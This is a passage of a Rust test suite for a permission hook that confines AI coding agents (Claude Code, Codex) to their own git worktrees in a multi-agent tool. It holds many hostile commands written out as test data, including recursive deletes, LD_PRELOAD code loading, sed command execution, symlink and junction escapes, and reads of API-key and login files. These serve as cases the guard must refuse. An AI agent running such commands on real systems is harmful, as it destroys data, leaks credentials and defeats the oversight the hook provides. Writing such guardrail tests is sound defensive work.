        "rm ~/.collab/*/*/rules",
        "rm -rf ../../..",
        "D=~/.collab/p/1; rm $D/rules",
        "D=$HOME/.collab/p/1 && rm $D/rules",
        "git checkout -B collab/alice",
        "git switch -C collab/alice",
        "git checkout -B main",
        "git update-ref refs/heads/main HEAD",
        "git branch -f main HEAD",
        "git branch -m main x",
    ] {
        assert!(said(c).is_some(), "{c}");
    }
    // one's own branches, a start point, and home outside the data go on
    for c in [
        "rm -rf ~/.cache/x",
        "rm target/*.o",
        "rm -rf /tmp/a*",
        "D=~/notes; rm $D/x",
        "git checkout -b fix main",
        "git switch -C collab/bob main",
        "git checkout main -- src/a.rs",
        "git checkout collab/alice -- src/a.rs",
        "git branch fix main",
        "git update-ref refs/heads/collab/bob HEAD",
        "git branch --contains main",
    ] {
        assert_eq!(said(c), None, "{c}");
    }
}

// Not on Windows: Git Bash's /tmp is a folder of its own, and the rule looks
// in C:\tmp. It does not find the clone and refuses it as any other.
#[cfg(unix)]
#[test]
fn a_standalone_scratch_clone_moves_its_own_main() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = Path::new("/homes/u/.collab/p/1/worktrees/bob");
    let said = |c: &str| redirected(data, Some("bob"), cwd, Some(Path::new("/homes/u")), c);
    let tmp = tempfile::tempdir_in("/tmp").unwrap();
    let root = tmp.path();
    let init = |dir: &str| assert!(std::process::Command::new("git").args(["init", "-q"]).arg(root.join(dir)).status().unwrap().success());
    // a repository of its own, one that shares objects, a bare one, a linked
    // worktree's .git file, and an empty .git that is no repository
    init("alone");
    init("bare");
    std::fs::rename(root.join("bare/.git"), root.join("after.git")).unwrap();
    init("shared");
    std::fs::write(root.join("shared/.git/objects/info/alternates"), "/elsewhere\n").unwrap();
    std::fs::create_dir_all(root.join("linked")).unwrap();
    std::fs::write(root.join("linked/.git"), "gitdir: /elsewhere\n").unwrap();
    std::fs::create_dir_all(root.join("empty/.git")).unwrap();
    // a .git that links to a real repository's: it can lead anywhere
    std::fs::create_dir_all(root.join("link")).unwrap();
    std::os::unix::fs::symlink(root.join("alone/.git"), root.join("link/.git")).unwrap();
    let r = root.display();
    for c in [
        format!("git -C {r}/alone checkout -q -B main"),
        format!("git -C '{r}/alone' branch -f main HEAD"),
        format!("git -C {r}/alone switch -C collab/alice"),
        // one that borrows objects has its own branches too
        format!("git -C {r}/shared checkout -q -B main"),
        // rows 54, 62, 112 of the refusals audit: a path by a variable, a
        // bare copy, and a clone that this command makes
        format!("s={r}; git -C \"$s/alone\" branch main"),
        format!("git --git-dir={r}/after.git update-ref refs/heads/main e7d9ff67"),
        format!("D={r}; git clone --quiet --bare --shared . \"$D/new.git\"; git --git-dir=\"$D/new.git\" update-ref refs/heads/main e7d9ff67; echo 'x'"),
        format!("D={r}; git clone -q --shared --branch collab/bob --single-branch . $D/as-main && git -C $D/as-main branch -m main"),
    ] {
        assert_eq!(said(&c), None, "{c}");
    }
    for c in [
        // a clone made elsewhere, or a linked worktree this command makes
        format!("git clone . {r}/other; git -C {r}/new checkout -B main"),
        format!("git worktree add {r}/new; git -C {r}/new checkout -B main"),
        format!("git clone . {r}/linked; git -C {r}/linked checkout -B main"),
        format!("export GIT_DIR=.git; git -C {r}/alone checkout -B main"),
        format!("git --git-dir={r}/after.git push origin collab/alice"),
        "git --git-dir=/homes/u/.collab/p/1/main/.git update-ref refs/heads/main HEAD".to_owned(),
        format!("git --git-dir={r}/after.git --work-tree=. checkout -B main"),
        format!("git -C {r}/linked checkout -q -B main"),
        format!("git -C {r}/empty checkout -q -B main"),
        format!("git -C {r}/link checkout -q -B main"),
        format!("git -C {r}/missing checkout -q -B main"),
        format!("git -C {r} checkout -q -B main"),
        format!("git -C {r}/alone push origin collab/alice"),
        format!("GIT_DIR=.git git -C {r}/alone checkout -B main"),
        format!("git -C {r}/alone -C .. checkout -B main"),
        "git -C $UNSET_IN_ANY_TEST checkout -B main".to_owned(),
        // a variable that may be plain text to the shell
        format!("D={r}/alone; git -C '$D' checkout -B main"),
        format!("T={r}/alone; D='$T'; git -C \"$D\" checkout -B main"),
        "git -C /homes/u/.collab/p/1/main checkout -B main".to_owned(),
    ] {
        assert!(said(&c).is_some(), "{c}");
    }
}

/// Windows, where Claude Code's Bash is Git Bash: a path written /c/
/// and the home as $USERPROFILE reach the data as C:\ does.
#[cfg(windows)]
#[test]
fn git_bash_s_drive_and_userprofile_reach_the_data() {
    let data = Path::new(r"C:\Users\u\.collab\p\1");
    let cwd = Path::new(r"C:\Users\u\.collab\p\1\worktrees\bob");
    let said = |c: &str| redirected(data, Some("bob"), cwd, Some(Path::new(r"C:\Users\u")), c);
    for c in [
        "rm -rf /c/Users/u/.collab",
        "rm -rf $USERPROFILE/.collab",
        "rm -rf ${USERPROFILE}/.collab/p",
        "echo x > /c/Users/u/.collab/p/1/worktrees/alice/a.rs",
        "D=/c/Users/u/.collab/p/1; rm $D/rules",
        "rm -rf C:/Users/u/.collab",
        // NTFS takes a path in any case (alice's 748 nit)
        "rm -rf /c/users/U/.Collab",
        "rm -rf c:/USERS/u/.collab/P",
        r#"echo x > "c:\users\u\.collab\p\1\worktrees\ALICE\a.rs""#,
    ] {
        assert!(said(c).is_some(), "{c}");
    }
    for c in ["rm -rf /c/Users/u/notes", "echo x > /tmp/a", "rm -rf $USERPROFILE/.cache/x"] {
        assert_eq!(said(c), None, "{c}");
    }
    let edit = |p: &str| closed(data, Some("bob"), cwd, "Edit", &json!({ "file_path": p }));
    assert!(edit(r"c:\users\u\.collab\p\1\worktrees\Alice\a.rs").is_some());
    assert!(edit(r"c:\USERS\u\.collab\p\1\rules").is_some());
    assert_eq!(edit(r"c:\users\u\.collab\p\1\worktrees\BOB\a.rs"), None);
}

/// A Codex member on Windows runs PowerShell: its commands
/// are held as a shell's are, once their \ and $env: are read.
#[test]
fn powershell_s_own_commands_are_held_as_a_shell_s() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = Path::new("/homes/u/.collab/p/1/worktrees/bob");
    let said = |c: &str| redirected(data, Some("bob"), cwd, Some(Path::new("/homes/u")), &powershell(c));
    // collab's data and another's tree: only a read runs
    for c in [
        r"Remove-Item ..\..\rules",
        r"Remove-Item -Recurse -Force ..\alice",
        r"Set-Content -Path ..\alice\a.rs -Value x",
        r"Set-Content ..\..\rules x",
        r"'x' | Out-File -FilePath ..\..\rules",
        r"Copy-Item a.rs ..\alice\a.rs",
        r"Move-Item ..\alice\a.rs a.rs",
        r"New-Item -ItemType Junction -Path up -Target ..\..",
        r"cmd /c mklink /J up ..\..",
        r"[IO.File]::WriteAllText('..\..\rules','x')",
        r"Remove-Item $env:HOME\.collab -Recurse",
        r"del ..\..\rules",
    ] {
        assert!(said(c).is_some(), "{c}");
    }
    for c in [
        r"Get-Content ..\..\rules",
        r"get-childitem ..\alice\src",
        r"Select-String x ..\alice\src\a.rs | Select-Object -First 3",
        r"Test-Path ..\alice\a.rs",
        r"git -C ..\alice log --oneline -3",
    ] {
        assert_eq!(said(c), None, "{c}");
    }
    // in its own tree a file is written by apply_patch, not by a cmdlet
    for c in [
        "Set-Content note.txt x",
        "set-content -Value x -Path note.txt",
        "'x' | Out-File note.txt",
        "Add-Content -Force note.txt x",
        r"(Get-Content src\a.rs) -replace 'a','b' | Set-Content src\a.rs",
        r"echo x > src\note.txt",
        "git log | Tee-Object -FilePath log.txt",
    ] {
        assert!(said(c).is_some_and(|m| m.contains("Change files with")), "{c}");
    }
    for c in ["Set-Content /tmp/note.txt x", "'x' | Out-File -FilePath /tmp/x", "Get-Content note.txt", r"cargo test > $env:TEMP\out.txt"] {
        assert_eq!(said(c), None, "{c}");
    }
    assert_eq!(powershell(r"gc $Env:USERPROFILE\.collab\p"), "gc $USERPROFILE/.collab/p");
    // the group's own rule, written as PowerShell writes it or not
    let rules = "Bash | Remove-Item build\\out | keep the build\nBash | $env:TOKEN | no token\nBash | Get-Date | no dates";
    let ruled = |c: &str| ruled(rules, "Bash", &json!({ "command": c }), &json!({ "command": powershell(c) }));
    assert_eq!(ruled(r"Remove-Item build\out\x.o").as_deref(), Some("keep the build"));
    assert_eq!(ruled("Remove-Item build/out/x.o").as_deref(), Some("keep the build"));
    assert_eq!(ruled("Write-Output $env:TOKEN").as_deref(), Some("no token"));
    assert_eq!(ruled("Get-Date").as_deref(), Some("no dates"));
    assert_eq!(ruled(r"Remove-Item build\tmp\x.o"), None);
}

/// A junction in its own tree opens nothing past it, as a symlink does
/// not: Windows makes one with no right a symlink needs.
#[cfg(windows)]
#[test]
fn a_junction_in_its_own_tree_opens_nothing_past_it() {
    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    let cwd = data.join(r"worktrees\bob");
    std::fs::create_dir_all(cwd.join("src")).unwrap();
    std::fs::create_dir_all(data.join(r"worktrees\alice\src")).unwrap();
    let junction = |name: &str, to: &Path| {
        let made = std::process::Command::new("cmd").args(["/c", "mklink", "/J"]).arg(cwd.join(name)).arg(to).output().unwrap();
        assert!(made.status.success(), "{made:?}");
    };
    junction("up", data);
    junction("her", &data.join(r"worktrees\alice"));
    let edit = |p: &str| closed(data, Some("bob"), &cwd, "Edit", &json!({ "file_path": p }));
    for p in [r"up\check", r"up\worktrees\alice\a.rs", r"her\a.rs", r"her\src\new.rs", "up/main/new.rs"] {
        assert!(edit(p).is_some_and(|m| m.contains("is collab's")), "{p}");
    }
    for p in [r"up\worktrees\bob\src\a.rs", r"src\a.rs"] {
        assert_eq!(edit(p), None, "{p}");
    }
    let shell = |c: &str| redirected(data, Some("bob"), &cwd, None, &powershell(c));
    assert!(shell(r"Set-Content up\check x").is_some());
    assert!(shell(r"Remove-Item her\src\a.rs").is_some());
    assert!(shell(r"Copy-Item src\a.rs her\a.rs").is_some());
}

#[test]
fn a_member_edits_only_its_own_worktree_of_collab_s_data() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = Path::new("/homes/u/.collab/p/1/worktrees/bob");
    let bob = Some("bob");
    let edit = |p: &str| closed(data, bob, cwd, "Edit", &json!({ "file_path": p }));
    // collab's own files, however the path is written, and another's tree
    for p in ["../../check", "/homes/u/.collab/p/1/rules", "src/../../../db/x", "../alice/src/a.rs", "./../../worktrees/bob2/a", "../../main/src/a.rs"] {
        assert!(edit(p).is_some_and(|m| m.contains("is collab's")), "{p}");
    }
    assert!(closed(data, bob, cwd, "NotebookEdit", &json!({ "notebook_path": "../../allowed" })).is_some());
    assert!(closed(data, bob, cwd, "Write", &json!({ "file_path": "../../check" })).is_some());
    // its own tree, and what is outside the data, go on; so do other tools
    for p in ["src/a.rs", "/homes/u/.collab/p/1/worktrees/bob/README.md", "/tmp/x", "../../../2/rules"] {
        assert_eq!(edit(p), None, "{p}");
    }
    assert_eq!(closed(data, bob, cwd, "Read", &json!({ "file_path": "../../check" })), None);
    // its own tree is the one its name gives, not the one it stands in
    let in_alice = Path::new("/homes/u/.collab/p/1/worktrees/alice");
    assert!(closed(data, bob, in_alice, "Edit", &json!({ "file_path": "src/a.rs" })).is_some());
    assert!(closed(data, bob, in_alice, "Edit", &json!({ "file_path": "../bob/a.rs" })).is_none());
    // with no name, an older collab's hook, the tree it stands in
    assert!(closed(data, None, cwd, "Edit", &json!({ "file_path": "src/a.rs" })).is_none());
    assert!(closed(data, None, cwd, "Edit", &json!({ "file_path": "../../check" })).is_some());
    // a member working in the project itself has no tree in the data
    assert!(closed(data, None, Path::new("/src/p"), "Edit", &json!({ "file_path": "/homes/u/.collab/p/1/check" })).is_some());
    // through the hook, with no rules file: the database is refused
    let dir = tempfile::tempdir().unwrap();
    let cwd = dir.path().join("worktrees/bob");
    let event = json!({ "tool_name": "Edit", "cwd": cwd, "tool_input": { "file_path": "../../db/x" } }).to_string();
    assert!(hook(dir.path(), bob, &event).is_some_and(|o| o.contains("deny")));
}

#[test]
fn an_edit_of_a_file_of_the_person_s_is_asked_of_the_person() {
    let dir = tempfile::tempdir().unwrap();
    let (data, bob) = (dir.path(), Some("bob"));
    let cwd = data.join("worktrees/bob");
    let decision = |event: serde_json::Value| -> (String, String) {
        let out: serde_json::Value = serde_json::from_str(&hook(data, bob, &event.to_string()).unwrap()).unwrap();
        let o = &out["hookSpecificOutput"];
        (o["permissionDecision"].as_str().unwrap().to_owned(), o["permissionDecisionReason"].as_str().unwrap().to_owned())
    };
    // each of them, by each edit tool, in a main turn out of plan mode
    for f in ["check", "check-timeout", "evidence", "rules", "roles", "allowed", "DESIGN.md"] {
        for (tool, key) in [("Edit", "file_path"), ("Write", "file_path"), ("MultiEdit", "file_path"), ("NotebookEdit", "notebook_path")] {
            let event = json!({ "tool_name": tool, "cwd": cwd, "permission_mode": "auto", "tool_input": { key: format!("../../{f}") } });
            let (d, why) = decision(event);
            assert_eq!(d, "ask", "{tool} {f}");
            assert!(why.starts_with(&format!("{RULE_ASK}collab's rule: ")) && why.contains("not yours to change"), "{why}");
        }
    }
    let at = |path: &str, mode: &str| json!({ "tool_name": "Write", "cwd": cwd, "permission_mode": mode, "tool_input": { "file_path": path } });
    // in plan mode and in a subagent it is refused, as before
    assert_eq!(decision(at("../../check", "plan")).0, "deny");
    let mut sub = at("../../check", "auto");
    sub["agent_id"] = json!("a1");
    assert_eq!(decision(sub).0, "deny");
    // the rest of collab's data, a key in env/, another's tree: refused
    for p in ["../../db/x", "../../env/bob", "../../roles/x", "../alice/src/a.rs", "../../main/check", "../../worktrees/alice/check"] {
        assert_eq!(decision(at(p, "auto")).0, "deny", "{p}");
    }
    // Move Lines and a Codex patch reach none of them
    let mv = json!({ "source": "src/a.rs", "target": "../../check" });
    assert!(refusal(data, bob, "mcp__collab__move_lines", &mv, &cwd, false, false).is_some());
    let patch = json!({ "command": "*** Begin Patch\n*** Add File: ../../check\n+x\n*** End Patch" });
    assert!(refusal(data, bob, "apply_patch", &patch, &cwd, true, false).is_some());
    // a shell write is refused, with the way that asks for a Claude Code
    // member, and without it for a Codex one, which has none
    let sh = json!({ "command": "echo x > ../../check" });
    assert!(refusal(data, bob, "Bash", &sh, &cwd, false, false).is_some_and(|m| m.ends_with(ASK_HINT)));
    assert!(refusal(data, bob, "Bash", &sh, &cwd, true, false).is_some_and(|m| !m.contains("collab asks the person")));
    let sh = json!({ "command": "echo x > ../../db/x" });
    assert!(refusal(data, bob, "Bash", &sh, &cwd, false, false).is_some_and(|m| !m.contains(ASK_HINT)));
}

#[test]
#[cfg(unix)]
fn a_link_to_the_database_named_as_a_file_of_the_person_s_is_refused() {
    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    std::fs::create_dir_all(data.join("worktrees/bob")).unwrap();
    std::fs::create_dir_all(data.join("db")).unwrap();
    std::os::unix::fs::symlink(data.join("db/x"), data.join("worktrees/bob/check")).unwrap();
    let cwd = data.join("worktrees/bob");
    assert_eq!(asked(data, Some("bob"), &cwd, "Write", &json!({ "file_path": "check" })), None);
    assert!(refusal(data, Some("bob"), "Write", &json!({ "file_path": "check" }), &cwd, false, false).is_some());
}

#[test]
#[cfg(unix)]
fn a_symlink_in_its_own_tree_opens_nothing_past_it() {
    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(cwd.join("src")).unwrap();
    std::fs::create_dir_all(data.join("worktrees/alice")).unwrap();
    // `ln -s ../.. up`: the data, through a path in its own tree
    std::os::unix::fs::symlink("../..", cwd.join("up")).unwrap();
    std::os::unix::fs::symlink("../alice", cwd.join("her")).unwrap();
    std::fs::create_dir_all(data.join("worktrees/alice/src")).unwrap();
    // past a symlink, ../ is the file system's: deep/../a.rs is alice's a.rs
    std::os::unix::fs::symlink("../alice/src", cwd.join("deep")).unwrap();
    // a link to what is not there yet: a write through it makes the data's file
    std::os::unix::fs::symlink("../../rules", cwd.join("ghost")).unwrap();
    // a loop this cannot follow
    std::os::unix::fs::symlink("loop", cwd.join("loop")).unwrap();
    let edit = |p: &str| closed(data, Some("bob"), &cwd, "Edit", &json!({ "file_path": p }));
    for p in ["up/check", "up/worktrees/alice/a.rs", "her/a.rs", "up/main/src/new.rs", "deep/../a.rs", "ghost", "loop/x", "src/../deep/../b.rs"] {
        assert!(edit(p).is_some_and(|m| m.contains("is collab's")), "{p}");
    }
    // through it back into its own tree, and its own files, go on
    for p in ["up/worktrees/bob/src/a.rs", "src/a.rs", "src/new/a.rs"] {
        assert_eq!(edit(p), None, "{p}");
    }
    // a redirect through it is refused as the direct path is
    let bash = |c: &str| redirected(data, Some("bob"), &cwd, None, c);
    assert!(bash("echo x > up/check").is_some());
    assert!(bash("cp src/a.rs deep/../a.rs").is_some());
    assert!(bash("cp src/a.rs ghost").is_some());
    assert!(bash("cp src/a.rs src/b.rs").is_none());
}

#[test]
fn an_openai_member_s_calls_are_held_to_the_same_rules() {
    // member carol in her worktree, as openai's permit.rs asks
    let data = Path::new("/tmp/cx/home/repo/c3a62d13");
    let cwd = data.join("worktrees/carol");
    let said = |tool: &str, command: &str| refusal(data, Some("carol"), tool, &serde_json::json!({"command": command}), &cwd, true, false);
    let patch = |p: &str| said("apply_patch", &format!("*** Begin Patch\n{p}\n*** End Patch"));
    // its own tree's patch and commit go on; moving main is refused
    assert!(patch("*** Add File: SPIKE.md\n+spike").is_none());
    assert!(said("Bash", "git add SPIKE.md && git commit -m 'spike commit'").is_none());
    assert!(said("Bash", "git branch -f main HEAD").is_some());
    // a patch reaching into collab's data or another's tree, by any of its heads
    for p in [
        "*** Add File: ../../rules\n+x",
        "*** Update File: src/a.rs\n@@\n-a\n+b\n*** Update File: ../alice/src/a.rs\n@@\n-a\n+b",
        "*** Delete File: /tmp/cx/home/repo/c3a62d13/check",
        "*** Update File: a.rs\n*** Move to: ../bob/a.rs",
    ] {
        assert!(patch(p).is_some(), "{p}");
    }
    assert!(patch("*** Update File: src/a.rs\n*** Move to: src/b.rs\n*** Add File: /tmp/x\n+x").is_none());
    // a shell redirect is Bash, as Claude Code's, and names its edit tool
    let redirect = said("Bash", "echo hi > notes.txt").unwrap();
    assert!(redirect.contains("your apply_patch tool") && !redirect.contains("Edit or Write"), "{redirect}");
    // Claude Code's hook event is named Edit or Write only
    let event = serde_json::json!({"tool_name": "Bash", "tool_input": {"command": "echo hi > notes.txt"}, "cwd": cwd});
    let hooked = hook(data, Some("carol"), &event.to_string()).unwrap();
    assert!(hooked.contains("your Edit or Write tool:") && !hooked.contains("apply_patch"), "{hooked}");
}

#[test]
fn mcp_settings_are_not_writable_from_a_member() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let file = crate::settings_paths::mcp_directory().unwrap().join("test-mcp-rules.json");
    let reason = |tool, input| refusal(data, Some("bob"), tool, &input, &cwd, false, false);
    assert!(reason("Edit", json!({"file_path": file})).is_some());
    assert!(reason("apply_patch", json!({"command": format!("*** Add File: {}\n+fixture", file.display())})).is_some());
    for cmd in [
        format!("printf fixture > '{}'", file.display()),
        format!("tee '{}'", file.display()),
        format!("rm '{}'", file.display()),
        "collab mcp-server add test https://example.invalid".to_owned(),
        "sh -c 'collab mcp-server remove test'".to_owned(),
        "collab mcp-server disable test".to_owned(),
        "collab mcp-server enable test".to_owned(),
    ] {
        assert!(reason("Bash", json!({"command": cmd})).is_some(), "{cmd}");
    }
    assert!(reason("Bash", json!({"command": "collab mcp-server list"})).is_none());
    assert!(reason("Edit", json!({"file_path": "src/mcp/tool.rs"})).is_none());
}

#[test]
fn a_member_cannot_ask_for_a_pairing_code_from_its_shell() {
    let temp = tempfile::tempdir().unwrap();
    let cwd = temp.path().join("worktrees/bob");
    let reason = |cmd: &str| refusal(temp.path(), Some("bob"), "Bash", &json!({"command": cmd}), &cwd, false, false);
    for cmd in ["collab web remote", "~/.local/bin/collab web remote x", "sh -c 'cd / && collab web remote'", "nohup collab web remote &"] {
        assert_eq!(reason(cmd).as_deref(), Some(PAIRING), "{cmd}");
    }
    assert!(reason("collab web --help").is_none());
}

#[test]
fn repository_trust_records_are_hidden_from_member_tools() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    std::fs::write(data.join("trust"), "v1\n").unwrap();
    let reason = |tool, input| refusal(data, Some("bob"), tool, &input, &cwd, false, false);
    assert!(reason("Read", json!({"file_path":"../../trust"})).is_some());
    assert!(reason("Grep", json!({"path":"../../trust"})).is_some());
    assert!(reason("Write", json!({"file_path":"../../trust.new"})).is_some());
    assert!(reason("Read", json!({"file_path":"trust"})).is_none());
    for command in ["cat ../../trust", "cat < ../../trust", "cp ../../trust copy", "printf 'v1' > ../../trust", "rm ../../trust"] {
        assert!(reason("Bash", json!({"command":command})).is_some(), "{command}");
    }
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(data.join("trust"), cwd.join("alias")).unwrap();
        assert!(reason("Read", json!({"file_path":"alias"})).is_some());
    }
}

#[test]
fn a_write_whose_target_this_cannot_tell_is_refused() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = data.join("worktrees/bob");
    let said = |c: &str| redirected(data, Some("bob"), &cwd, Some(Path::new("/homes/u")), c);
    for c in [
        "echo x >> $PWD/../../allowed",
        "echo x >> \"${PWD}\"/../../allowed",
        "rm $PWD/../../rules",
        "cd .. && rm $PWD/../rules",
        "cat x >& ../../rules",
        "cat x >&../../rules",
        "cd .. && cd bob && echo x > $OLDPWD/../rules",
        "tee $DIR/../x",
        "rm $UNSET_IN_ANY_TEST/rules",
        "echo x > \"$(pwd)/../../allowed\"",
        "cp a `pwd`/../../rules",
    ] {
        assert!(said(c).is_some(), "{c}");
    }
    // a variable this cannot tell, with no way up nor a name of collab's,
    // goes on as before
    for c in [
        "rm $TMPDIR/x",
        "tee $DIR/x",
        "for f in a b; do cat $f > \"$f.out\"; done",
        "mkdir -p $UNSET_IN_ANY_TEST/x",
        "cat x 2>&1",
        "echo x >&2",
        "echo x 1>&-",
        "echo $PWD",
        "cat $PWD/src/a.rs",
        "cd /tmp && echo x > $PWD/y",
        "echo x > /tmp/$USER.log",
        "A=/tmp/x; rm $A",
    ] {
        assert_eq!(said(c), None, "{c}");
    }
}

#[test]
fn a_subshell_s_cd_ends_with_the_subshell() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = data.join("worktrees/bob");
    let said = |c: &str| redirected(data, Some("bob"), &cwd, Some(Path::new("/homes/u")), c);
    // written with / on Windows too: the shell drops an unquoted \
    let bob = "/homes/u/.collab/p/1/worktrees/bob";
    // the recorded case: the pipeline's redirect is in scratch, where the
    // subshell came from
    for c in [
        format!("cd /tmp/collab-rules-dir; (cd {bob}; printf '%s\\n' x) | cat > audit-scratch-check.txt"),
        format!("cd /tmp/collab-rules-dir && (cd {bob} && git diff --no-index a b) | sed s/a/b/ > bar.patch"),
        format!("cd /tmp/collab-rules-dir; (cd {bob}; (cd /tmp; printf x) ; printf y) > out.txt"),
    ] {
        assert_eq!(said(&c), None, "{c}");
    }
    for c in [
        // a redirect inside the subshell is in the worktree
        format!("cd /tmp/collab-rules-dir; (cd {bob}; printf x > a.txt)"),
        // the parent is the worktree, or main
        "(cd /tmp/collab-rules-dir; printf x) | cat > a.txt".to_owned(),
        "(cd /tmp/collab-rules-dir); printf x > a.txt".to_owned(),
        "cd /homes/u/.collab/p/1/main; (cd /tmp/collab-rules-dir; printf x) | cat > out.txt".to_owned(),
        format!("cd /tmp/collab-rules-dir; (cd /tmp; (cd {bob}); printf x > {bob}/a.txt)"),
    ] {
        assert!(said(&c).is_some(), "{c}");
    }
}

#[test]
fn oldpwd_is_the_hook_s_own_until_a_cd_makes_it_the_command_s() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = data.join("worktrees/bob");
    let said = |c: &str| redirected(data, Some("bob"), &cwd, Some(Path::new("/homes/u")), c);
    // SAFETY: nextest runs each test in its own process
    unsafe { std::env::set_var("OLDPWD", "/tmp/old") };
    // /tmp/old/../x is /tmp/x: a path, not an unknown one
    assert_eq!(said("echo x > $OLDPWD/../x"), None);
    // after a cd it is the directory the command left: bob
    assert!(said("cd /tmp && echo x > $OLDPWD/../../rules").is_some());
    // bob's own tree: an edit by redirect, not an unknown path
    assert!(said("cd /tmp && echo x > $OLDPWD/y").is_some_and(|r| r.contains("shell redirect")));
}

#[test]
fn only_named_go_query_forms_pass_as_reads() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = data.join("worktrees/alice");
    let check = |command: &str| redirected(data, Some("alice"), &cwd, Some(Path::new("/homes/u")), command);
    for dir in ["../../main", "../bob"] {
        for command in [
            "go version",
            "go env GOPATH",
            "go env GOPATH GOROOT",
            "go env -json",
            "go env -json GOPATH",
            "go doc fmt.Println",
            "go doc fmt Println",
            "go list",
            "go list ./...",
            "go list -m all",
            "go list -json ./...",
            "go list -m -json all",
        ] {
            assert_eq!(check(&format!("cd {dir} && {command}")), None, "{command}");
            assert_eq!(read_exception(command, "default"), None, "{command}");
            let plan = read_exception(command, "plan");
            if command.starts_with("go list") || command.starts_with("go doc") {
                assert_eq!(plan.as_deref(), Some("Go can write go.sum or go.work.sum. Run it after the plan is approved"), "{command}");
            } else {
                assert_eq!(plan, None, "{command}");
            }
        }
        for command in ["go env GOTOOLCHAIN", "go env GOMOD", "go env GOWORK"] {
            assert_eq!(check(&format!("cd {dir} && {command}")), None, "{command}");
            assert_eq!(read_exception(command, "plan"), None, "{command}");
        }
        for command in [
            "go version -m",
            "go env",
            "go env -UNKNOWN GOMOD",
            "./go env GOMOD",
            "go env -w GOPATH=/tmp/go",
            "go env -u GOPATH",
            "go doc -http",
            "go list -export",
            "go list -compiled",
            "go list -mod=readonly",
            "go list -mod=mod",
            "go list -modfile other.mod",
            "go list -overlay files.json",
            "go list -toolexec helper",
            "go list -C ../bob",
            "go -C ../bob list",
            "go list -m -u",
            "go list ./... -u",
            "go list -json=SomeField ./...",
            "xargs go list",
            "go build",
            "go test",
        ] {
            assert!(check(&format!("cd {dir} && {command}")).is_some_and(|why| why.contains("as a read")), "{command}");
            assert!(read_exception(command, "default").is_some(), "{command}");
            assert!(read_exception(command, "plan").is_some(), "{command}");
        }
    }
}

#[test]
fn go_settings_refuse_even_a_read_only_go_env_query() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = data.join("worktrees/alice");
    let check = |command: &str| redirected(data, Some("alice"), &cwd, Some(Path::new("/homes/u")), command);
    for (set, key) in [("GOFLAGS=-mod=mod", "GOFLAGS"), ("GOENV=/tmp/go.env", "GOENV"), ("GOTOOLCHAIN=auto", "GOTOOLCHAIN"), ("GONOSUMDB=*", "GONOSUMDB")] {
        for command in [
            format!("cd ../../main && {set} go env GOMOD"),
            format!("export {set}; cd ../../main && go env GOMOD"),
            format!("export {key}; cd ../../main && go env GOMOD"),
        ] {
            assert!(check(&command).is_some_and(|why| why.contains(key)), "{command}");
            assert!(read_exception(&command, "plan").is_some(), "{command}");
        }
    }
    for (command, key) in [
        ("cd ../../main && GOFLAGS=-mod=mod go list", "GOFLAGS"),
        ("cd ../../main && GOTOOLCHAIN=go1.99 go version", "GOTOOLCHAIN"),
        ("export GOFLAGS=-mod=mod; cd ../../main && go list", "GOFLAGS"),
    ] {
        assert!(check(command).is_some_and(|why| why.contains(key)), "{command}");
    }
}

#[test]
fn a_setting_that_loads_code_or_a_sed_that_runs_one_is_no_read() {
    for c in [
        "PATH=tools cat x",
        "LD_PRELOAD=/tmp/x.so ls",
        "env LD_PRELOAD=/tmp/x.so ls",
        "DYLD_INSERT_LIBRARIES=x ls",
        "BASH_ENV=x cat y",
        "LESSOPEN='|sh %s' less x",
        "sed '1e id' f",
        "sed -n 's/a/id/e' f",
        "sed -e 'e id' f",
        "sed -n -e '/x/{e id' -e '}' f",
        "sed -f script.sed f",
        "env -S'cat x'",
        "env -S 'cat x'",
        "env --split-string='cat x'",
    ] {
        assert!(read_exception(c, "default").is_some(), "{c}");
    }
    for c in [
        "LC_ALL=C grep x f",
        "RUST_BACKTRACE=1 cargo nextest run",
        "sed -n 1,5p src/editor.rs",
        "sed -n '/fn main/,/^}/p' src/main.rs",
        "sed 's/a/b/g' f",
        "sed -n '/e/p' f",
        "sed -n '/re/p' f",
        "sed -e 's/e/x/' f",
        "sed -E 's/(a)+e/\\1/g' f",
        "sed -n -e '3p' -e '/end/p' f",
        // a multi-byte flag is passed over, not cut
        "sed -né 1p f",
        "sed -ée 1p f",
    ] {
        assert_eq!(read_exception(c, "default"), None, "{c}");
    }
    assert!(read_exception("sed -né 1e f", "default").is_some());
    // what env -S runs is held as a shell's -c is
    for c in ["env -S'sed -i s/a/b/ f'", "env --split-string='sed -i s/a/b/ f'"] {
        assert!(runs(c, 0).is_some(), "{c}");
    }
}

#[test]
fn collab_s_credentials_are_read_by_no_member_call() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let home = crate::platform::paths::collab_home().unwrap();
    let reason = |tool, input| refusal(data, Some("bob"), tool, &input, &cwd, false, false);
    // with /, as Git Bash reads \ as an escape
    let shown = |p: &Path| p.display().to_string().replace('\\', "/");
    let (key, login, token) = (shown(&home.join("openai-api-key.json")), shown(&home.join("codex-login.json")), shown(&home.join("mcp/fixture.token")));
    let all = shown(&home);
    let env = shown(&data.join("env/bob"));
    for (tool, input) in [
        ("Read", json!({"file_path": key})),
        ("Read", json!({"file_path": login})),
        ("Read", json!({"file_path": env})),
        ("Grep", json!({"path": all, "pattern": "token"})),
    ] {
        assert!(reason(tool, input.clone()).is_some(), "{tool} {input}");
    }
    for c in [
        format!("cat {key}"),
        format!("base64 {login}"),
        format!("cat < {key}"),
        format!("cat {token}"),
